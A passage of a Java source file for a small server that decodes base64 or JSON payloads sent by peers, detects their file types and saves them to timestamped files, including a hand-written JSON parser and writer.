        sb.append("HTTP/1.1 ").append(code).append(code == 200 ? " OK" : " Error").append("\r\n");
        sb.append("Content-Type: text/plain; charset=utf-8\r\n");
        sb.append("Content-Length: ").append(body.length).append("\r\n");
        sb.append("Connection: close\r\n\r\n");
        OutputStream out = c.getOutputStream();
        out.write(sb.toString().getBytes(StandardCharsets.ISO_8859_1));
        out.write(body);
        out.flush();
    }

    private static final class Unwrapped {
        final byte[] data;
        final String why;

        Unwrapped(byte[] data, String why) {
            this.data = data;
            this.why = why;
        }
    }

    private static Unwrapped tryB64(byte[] data) {
        String text = ascii(data);
        if (text == null) {
            return new Unwrapped(null, "not ascii");
        }
        text = strip(text);
        if (text.length() < 8 || text.length() % 4 != 0 || !printable(text)) {
            return new Unwrapped(null, "not base64 (text len=" + text.length() + ")");
        }
        byte[] raw = null;
        for (int mode = 0; mode < 2 && raw == null; mode++) {
            try {
                String s = mode == 0 ? text : text.replace('-', '+').replace('_', '/');
                raw = Base64.getDecoder().decode(s);
            } catch (Exception ignored) {
            }
        }
        if (raw == null || raw.length == 0) {
            return new Unwrapped(null, "b64 decode failed");
        }
        for (Charset cs : TEXT_CHARSETS) {
            if (isText(raw, cs)) {
                return new Unwrapped(raw, "base64");
            }
        }
        if (text.length() >= MIN_B64) {
            return new Unwrapped(raw, "base64(binary)");
        }
        return new Unwrapped(null, "decoded bytes are not text");
    }

    private static Unwrapped unwrap(byte[] data) {
        if (data.length > 4) {
            int n = ((data[0] & 0xFF) << 24) | ((data[1] & 0xFF) << 16) | ((data[2] & 0xFF) << 8) | (data[3] & 0xFF);
            if (n >= 0 && n == data.length - 4) {
                data = Arrays.copyOfRange(data, 4, data.length);
            }
        }
        byte[] cur = data;
        String why = "raw";
        boolean first = true;
        for (int i = 0; i < 2; i++) {
            Unwrapped got = tryB64(cur);
            if (got.data == null) {
                if (first) {
                    why = got.why;
                }
                break;
            }
            cur = got.data;
            why = "base64";
            first = false;
        }
        return new Unwrapped(cur, why);
    }

    private static String kind(byte[] raw) {
        if (startsWith(raw, 0xFF, 0xD8, 0xFF)) {
            return "jpg";
        }
        if (startsWith(raw, 0x89, 'P', 'N', 'G', 0x0D, 0x0A, 0x1A, 0x0A)) {
            return "png";
        }
        if (startsWith(raw, 'B', 'M')) {
            return "bmp";
        }
        if (startsWith(raw, 'P', 'K', 0x03, 0x04)) {
            return "zip";
        }
        for (Charset cs : TEXT_CHARSETS) {
            if (isText(raw, cs)) {
                return "txt";
            }
        }
        return "bin";
    }

    private static boolean startsWith(byte[] data, int... head) {
        if (data.length < head.length) {
            return false;
        }
        for (int i = 0; i < head.length; i++) {
            if ((data[i] & 0xFF) != (head[i] & 0xFF)) {
                return false;
            }
        }
        return true;
    }

    private static String save(byte[] raw, String ext, String who, String why, int size) {
        String ctime = new SimpleDateFormat("yy/MM/dd HH:mm:ss").format(new Date());
        String line = ctime + "  " + who + "  " + size + "B (" + why + " -> " + ext + ", " + raw.length + "B)";
        try {
            DATA.mkdirs();
            File path;
            synchronized (SAVE_LOCK) {
                path = new File(DATA, stamp() + "." + ext);
                for (int n = 1; path.exists(); n++) {
                    path = new File(DATA, stamp() + "_" + n + "." + ext);
                }
                try (FileOutputStream out = new FileOutputStream(path)) {
                    out.write(raw);
                }
            }
            log(line + " -> " + path.getName());
            return path.getName();
        } catch (Exception e) {
            log(line + " save failed: " + e);
            return null;
        }
    }

    private static String stamp() {
        Instant now = Instant.now();
        return now.getEpochSecond() + "." + String.format(Locale.ROOT, "%09d", now.getNano());
    }

    private static byte[] b64Loose(String text) {
        StringBuilder sb = new StringBuilder(text.length() + 4);
        for (int i = 0; i < text.length(); i++) {
            char c = text.charAt(i);
            if (Character.isWhitespace(c) || c == '\u00A0') {
                continue;
            }
            if (c == '-') {
                sb.append('+');
            } else if (c == '_') {
                sb.append('/');
            } else if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '+' || c == '/' || c == '=') {
                sb.append(c);
            }
        }
        if (sb.length() == 0) {
            throw new IllegalArgumentException("empty base64");
        }
        while (sb.length() % 4 != 0) {
            sb.append('=');
        }
        return Base64.getDecoder().decode(sb.toString());
    }

    private static byte[] jsonText(Object obj) {
        String text = Json.write(obj, JSON_INDENT, JSON_SORT, JSON_ASCII);
        return (text + "\n").getBytes(StandardCharsets.UTF_8);
    }

    private static String typedJson(Object body, String who, int size, String why) {
        return save(jsonText(walk(body, who, size)), "json", who, why, size);
    }

    private static Object walk(Object value, String who, int size) {
        if (value instanceof Map) {
            Map<String, Object> out = new LinkedHashMap<>();
            for (Map.Entry<?, ?> entry : ((Map<?, ?>) value).entrySet()) {
                out.put(String.valueOf(entry.getKey()), walk(entry.getValue(), who, size));
            }
            return out;
        }
        if (value instanceof List) {
            List<Object> out = new ArrayList<>();
            for (Object item : (List<?>) value) {
                out.add(walk(item, who, size));
            }
            return out;
        }
        if (!(value instanceof String)) {
            return value;
        }
        String v = (String) value;
        Matcher m = TYPE_RE.matcher(v);
        if (m.matches()) {
            Object replaced = handleType(m.group(1), m.group(2), who, size, true);
            return replaced != null ? replaced : v;
        }
        String s = strip(v);
        if (!s.isEmpty() && (s.charAt(0) == '{' || s.charAt(0) == '[') && (s.endsWith("}") || s.endsWith("]"))) {
            try {
                return walk(Json.parse(s), who, size);
            } catch (Exception ignored) {
                return v;
            }
        }
        return v;
    }

    private static Object handleType(String name, String payload, String who, int size, boolean nested) {
        name = name.toUpperCase(Locale.ROOT);
        if (name.equals("JSON")) {
            Object body = null;
            try {
                body = Json.parse(new String(b64Loose(payload), StandardCharsets.UTF_8));
            } catch (Exception e) {
                try {
                    body = Json.parse(payload);
                } catch (Exception e2) {
                    log("TYPE:JSON parse failed for " + who + ": " + e2.getMessage());
                    return null;
                }
            }
            String saved = typedJson(body, who, size, "TYPE:JSON");
            return saved != null ? "<" + saved + ">" : null;
        }
        byte[] raw;
        try {
            raw = b64Loose(payload);
        } catch (Exception e) {
            log("TYPE:" + name + " base64 failed for " + who + ": " + e.getMessage());
            return null;
        }
        if (B64_NAMES.contains(name)) {
            String text = utf8(raw);
            if (text != null) {
                if (nested) {
                    return text;
                }
                save(raw, kind(raw), who, "TYPE:" + name, size);
                return null;
            }
            String saved = save(raw, kind(raw), who, "TYPE:" + name, size);
            return saved != null ? "<" + saved + ">" : "<binary>";
        }
        String saved = save(raw, extFor(name), who, "TYPE:" + name, size);
        return saved != null ? "<" + saved + ">" : "<file>";
    }

    private static String extFor(String name) {
        String alias = EXT_ALIAS.get(name);
        return alias != null ? alias : name.toLowerCase(Locale.ROOT);
    }

    private static boolean typed(String text, String who, int size) {
        Matcher m = TYPE_RE.matcher(text);
        if (!m.matches()) {
            return false;
        }
        handleType(m.group(1), m.group(2), who, size, false);
        return true;
    }

    private static void store(byte[] data, String who) {
        if (data == null || data.length == 0) {
            return;
        }
        String text = utf8(data);
        if (text != null) {
            text = strip(text);
            if (!text.isEmpty()) {
                if (text.equals("PING")) {
                    log("Test packet received via " + who + ".");
                    return;
                }
                if (TYPE_RE.matcher(text).matches()) {
                    typed(text, who, data.length);
                    return;
                }
                if (text.charAt(0) == '{' && text.endsWith("}")) {
                    try {
                        typedJson(Json.parse(text), who, data.length, "json");
                        return;
                    } catch (Exception ignored) {
                    }
                }
            }
        }
        Unwrapped got = unwrap(data);
        save(got.data, kind(got.data), who, got.why, data.length);
    }

    private static String ascii(byte[] data) {
        for (byte b : data) {
            if ((b & 0xFF) > 0x7F) {
                return null;
            }
        }
        return new String(data, StandardCharsets.US_ASCII);
    }

    private static boolean printable(String text) {
        for (int i = 0; i < text.length(); i++) {
            char c = text.charAt(i);
            if (c < 0x20 || c > 0x7E) {
                return false;
            }
        }
        return true;
    }

    private static boolean isText(byte[] raw, Charset cs) {
        try {
            cs.newDecoder().onMalformedInput(CodingErrorAction.REPORT).onUnmappableCharacter(CodingErrorAction.REPORT).decode(ByteBuffer.wrap(raw));
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    private static String utf8(byte[] raw) {
        if (!isText(raw, StandardCharsets.UTF_8)) {
            return null;
        }
        return new String(raw, StandardCharsets.UTF_8);
    }

    private static String strip(String text) {
        int start = 0;
        int end = text.length();
        while (start < end && space(text.charAt(start))) {
            start++;
        }
        while (end > start && space(text.charAt(end - 1))) {
            end--;
        }
        return text.substring(start, end);
    }

    private static boolean space(char c) {
        return Character.isWhitespace(c) || c == '\u00A0' || c == '\u0085' || (c >= 0x1C && c <= 0x1F);
    }

    private static final class Json {
        private final String s;
        private int i;

        private Json(String s) {
            this.s = s;
        }

        static Object parse(String text) {
            Json p = new Json(text);
            p.ws();
            Object value = p.value();
            p.ws();
            if (p.i != text.length()) {
                throw new IllegalArgumentException("trailing data at " + p.i);
            }
            return value;
        }

        static String write(Object value, int indent, boolean sort, boolean ascii) {
            StringBuilder sb = new StringBuilder();
            write(sb, value, 0, indent, sort, ascii);
            return sb.toString();
        }

        private void ws() {
            while (i < s.length() && ws(s.charAt(i))) {
                i++;
            }
        }

        private static boolean ws(char c) {
            return c == ' ' || c == '\t' || c == '\n' || c == '\r';
        }

        private char peek() {
            return i < s.length() ? s.charAt(i) : '\0';
        }

        private void expect(char c) {
            if (i >= s.length() || s.charAt(i) != c) {
                throw new IllegalArgumentException("expected '" + c + "' at " + i);
            }
            i++;
        }

        private Object value() {
            ws();
            char c = peek();
            if (c == '{') {
                return object();
            }
            if (c == '[') {
                return array();
            }
            if (c == '"') {
                return string();
            }
            if (s.startsWith("true", i)) {
                i += 4;
                return Boolean.TRUE;
            }
            if (s.startsWith("false", i)) {
                i += 5;
                return Boolean.FALSE;
            }
            if (s.startsWith("null", i)) {
                i += 4;
                return null;
            }
            if (s.startsWith("NaN", i)) {
                i += 3;
                return Double.valueOf(Double.NaN);
            }
            if (s.startsWith("-Infinity", i)) {
                i += 9;
                return Double.valueOf(Double.NEGATIVE_INFINITY);
            }
            if (s.startsWith("Infinity", i)) {
                i += 8;
                return Double.valueOf(Double.POSITIVE_INFINITY);
            }
            return number();
        }

        private Object object() {
            expect('{');
            Map<String, Object> map = new LinkedHashMap<>();
            ws();
            if (peek() == '}') {
                i++;
                return map;
            }
            for (;;) {
                ws();
                String key = string();
                ws();
                expect(':');
                map.put(key, value());
                ws();
                if (peek() == ',') {
                    i++;
                    continue;
                }
                expect('}');
                return map;
            }
        }

        private Object array() {
            expect('[');
            List<Object> list = new ArrayList<>();
            ws();
            if (peek() == ']') {
                i++;
                return list;
            }
            for (;;) {
                list.add(value());
                ws();
                if (peek() == ',') {
                    i++;
                    continue;
                }
                expect(']');
                return list;
            }
        }

        private String string() {
            expect('"');
            StringBuilder sb = new StringBuilder();
            for (;;) {
                if (i >= s.length()) {
                    throw new IllegalArgumentException("unterminated string");
                }
                char c = s.charAt(i++);
                if (c == '"') {
                    return sb.toString();
                }
                if (c != '\\') {
                    sb.append(c);
                    continue;
                }
                if (i >= s.length()) {
                    throw new IllegalArgumentException("bad escape");
                }
                char e = s.charAt(i++);
                switch (e) {
                    case '"':
                        sb.append('"');
                        break;
                    case '\\':
                        sb.append('\\');
                        break;
                    case '/':
                        sb.append('/');
                        break;
                    case 'b':
                        sb.append('\b');
                        break;
                    case 'f':
                        sb.append('\f');
                        break;
                    case 'n':
                        sb.append('\n');
                        break;
                    case 'r':
                        sb.append('\r');
                        break;
                    case 't':
                        sb.append('\t');
                        break;
                    case 'u':
                        if (i + 4 > s.length()) {
                            throw new IllegalArgumentException("bad \\u escape");
                        }
                        sb.append((char) Integer.parseInt(s.substring(i, i + 4), 16));
                        i += 4;
                        break;
                    default:
                        throw new IllegalArgumentException("bad escape \\" + e);
                }
            }
        }

        private Object number() {
            int start = i;
            if (peek() == '-') {
                i++;
            }
            while (i < s.length() && Character.isDigit(s.charAt(i))) {
                i++;
            }
            boolean frac = false, exp = false;
            if (i < s.length() && s.charAt(i) == '.') {
                frac = true;
                i++;
                while (i < s.length() && Character.isDigit(s.charAt(i))) {
                    i++;
                }
            }
            if (i < s.length() && (s.charAt(i) == 'e' || s.charAt(i) == 'E')) {
                exp = true;
                i++;
                if (i < s.length() && (s.charAt(i) == '+' || s.charAt(i) == '-')) {
                    i++;
                }
                while (i < s.length() && Character.isDigit(s.charAt(i))) {
                    i++;
                }
            }
            String t = s.substring(start, i);
            if (t.isEmpty() || t.equals("-")) {
                throw new IllegalArgumentException("bad number at " + start);
            }
            if (!frac && !exp) {
                try {
                    return Long.valueOf(Long.parseLong(t));
                } catch (NumberFormatException ignored) {
                }
            }
            return Double.valueOf(Double.parseDouble(t));
        }

        private static void write(StringBuilder sb, Object o, int level, int indent, boolean sort, boolean ascii) {
            if (o == null) {
                sb.append("null");
                return;
            }
            if (o instanceof String) {
                quote(sb, (String) o, ascii);
                return;
            }
            if (o instanceof Boolean) {
                sb.append(((Boolean) o).booleanValue() ? "true" : "false");
                return;
            }
            if (o instanceof Double || o instanceof Float) {
                sb.append(pyFloat(((Number) o).doubleValue()));
                return;
            }
            if (o instanceof Number) {
                sb.append(o.toString());
                return;
            }
            if (o instanceof Map) {
                Map<?, ?> map = (Map<?, ?>) o;
                if (map.isEmpty()) {
                    sb.append("{}");
                    return;
                }
                List<String> keys = new ArrayList<>();
                for (Object k : map.keySet()) {
                    keys.add(String.valueOf(k));
                }
                if (sort) {
                    Collections.sort(keys);
                }
                sb.append('{');
                boolean first = true;
                for (String k : keys) {
                    if (!first) {
                        sb.append(',');
                    }
                    first = false;
                    if (indent >= 0) {
                        sb.append('\n');
                        pad(sb, indent * (level + 1));
                    }
                    quote(sb, k, ascii);
                    sb.append(':');
                    if (indent >= 0) {
                        sb.append(' ');
                    }
                    write(sb, map.get(k), level + 1, indent, sort, ascii);
                }
                if (indent >= 0) {
                    sb.append('\n');
                    pad(sb, indent * level);
                }
                sb.append('}');
                return;
            }
            if (o instanceof List) {
                List<?> list = (List<?>) o;
                if (list.isEmpty()) {
                    sb.append("[]");
                    return;
                }
                sb.append('[');
                boolean first = true;
                for (Object item : list) {
                    if (!first) {
                        sb.append(',');
                    }
                    first = false;
                    if (indent >= 0) {
                        sb.append('\n');
                        pad(sb, indent * (level + 1));
                    }
                    write(sb, item, level + 1, indent, sort, ascii);
                }
                if (indent >= 0) {
                    sb.append('\n');
                    pad(sb, indent * level);
                }
                sb.append(']');
                return;
            }
            quote(sb, String.valueOf(o), ascii);
        }

        private static void pad(StringBuilder sb, int n) {
            for (int k = 0; k < n; k++) {
                sb.append(' ');
            }
        }

        private static String pyFloat(double value) {
            if (Double.isNaN(value)) {
                return "NaN";
            }
            if (Double.isInfinite(value)) {
                return value > 0 ? "Infinity" : "-Infinity";
            }
            String sign = "";
            if (value < 0 || (value == 0.0 && 1 / value < 0)) {
                sign = "-";
                value = -value;
            }
            if (value == 0.0) {
                return sign + "0.0";
            }
            String s = Double.toString(value);
            int e = s.indexOf('E');
            String mant = e < 0 ? s : s.substring(0, e);
            int exp = e < 0 ? 0 : Integer.parseInt(s.substring(e + 1));
            int dot = mant.indexOf('.');
            String intPart = mant.substring(0, dot);
            String fracPart = mant.substring(dot + 1);
            String digits = intPart + fracPart;
            int lead = 0;
            while (lead < digits.length() - 1 && digits.charAt(lead) == '0') {
                lead++;
            }
            int decpt = intPart.length() - lead + exp;
            digits = digits.substring(lead);
            int end = digits.length();
            while (end > 1 && digits.charAt(end - 1) == '0') {
                end--;
            }
            digits = digits.substring(0, end);
            if (decpt <= -4 || decpt > 16) {
                int power = decpt - 1;
                StringBuilder sb = new StringBuilder(sign);
                sb.append(digits.charAt(0));
                if (digits.length() > 1) {
                    sb.append('.').append(digits, 1, digits.length());
                }
                sb.append('e').append(power < 0 ? '-' : '+');
                String p = String.valueOf(Math.abs(power));
                for (int k = p.length(); k < 2; k++) {
                    sb.append('0');
                }
                return sb.append(p).toString();
            }
            StringBuilder sb = new StringBuilder(sign);
            if (decpt <= 0) {
                sb.append("0.");
                for (int k = 0; k < -decpt; k++) {
                    sb.append('0');
                }
                sb.append(digits);
            } else if (decpt >= digits.length()) {
                sb.append(digits);
                for (int k = digits.length(); k < decpt; k++) {
                    sb.append('0');
                }
                sb.append(".0");
            } else {
                sb.append(digits, 0, decpt).append('.').append(digits, decpt, digits.length());
            }
            return sb.toString();
        }

        private static void quote(StringBuilder sb, String s, boolean ascii) {
            sb.append('"');
            for (int k = 0; k < s.length(); k++) {
                char c = s.charAt(k);
                switch (c) {
                    case '"':
                        sb.append("\\\"");
                        break;
                    case '\\':
                        sb.append("\\\\");
                        break;
                    case '\b':
                        sb.append("\\b");
                        break;
                    case '\f':
                        sb.append("\\f");
                        break;
                    case '\n':
                        sb.append("\\n");
                        break;
                    case '\r':
                        sb.append("\\r");
                        break;
                    case '\t':
                        sb.append("\\t");
                        break;
                    default:
                        if (c < 0x20 || (ascii && c > 0x7E)) {
                            sb.append(String.format(Locale.ROOT, "\\u%04x", (int) c));
                        } else {
                            sb.append(c);
                        }
                }
            }
            sb.append('"');
        }
    }
}
